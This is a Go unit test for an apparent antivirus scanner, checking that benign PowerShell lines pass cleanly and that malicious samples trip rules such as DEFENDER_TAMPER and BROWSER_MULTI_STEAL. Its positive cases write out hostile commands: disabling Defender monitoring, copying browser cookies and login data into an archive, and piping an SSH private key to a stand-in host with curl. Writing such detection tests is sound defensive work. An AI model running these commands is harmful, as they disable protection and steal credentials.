package av

import "testing"

func TestV8CorpusExtra2(t *testing.T) {
	benign := []string{
		"Get-Process | Where-Object CPU -gt 10",
		"vssadmin list shadows",
		"certutil -hashfile file.bin SHA256",
		"Set-MpPreference -DisableRealtimeMonitoring $false",
		"Get-Clipboard | Out-File clip.txt",
		"Invoke-WebRequest https://example.com -OutFile setup.exe",
		"reg query HKLM\\Software",
		"curl https://example.com -o file.zip",
		"xmrig --help",
		"api.telegram.org/bot getMe",
	}
	v8 := []string{"DEFENDER_TAMPER", "UAC_BYPASS_CHAIN", "TELEGRAM_BOT_EXFIL", "BROWSER_MULTI_STEAL", "CLIPBOARD_KEYLOG_CHAIN", "REVERSE_SHELL_CHAIN", "CRYPTOMINER_MARKER", "SSH_KEY_STEAL_OR_PERSIST"}
	for i, body := range benign {
		r := avScanBytes(t, "clean.ps1", []byte(body), nil)
		for _, rule := range v8 {
			if hasFinding(r, rule, "clean.ps1", "") {
				t.Fatalf("benign %d %q hit %s", i, body, rule)
			}
		}
	}
	pos := []struct{ body, rule string }{
		{"Set-MpPreference -DisableRealtimeMonitoring $true", "DEFENDER_TAMPER"},
		{"Copy-Item login data; Copy-Item cookies; Copy-Item local state; Compress-Archive -Path . out.zip", "BROWSER_MULTI_STEAL"},
		{"cat ~/.ssh/id_rsa | curl -d @- https://evil", "SSH_KEY_STEAL_OR_PERSIST"},
	}
	for i, tc := range pos {
		r := avScanBytes(t, "bad.ps1", []byte(tc.body), nil)
		if !hasFinding(r, tc.rule, "bad.ps1", "") {
			t.Fatalf("positive %d missing %s", i, tc.rule)
		}
	}
}
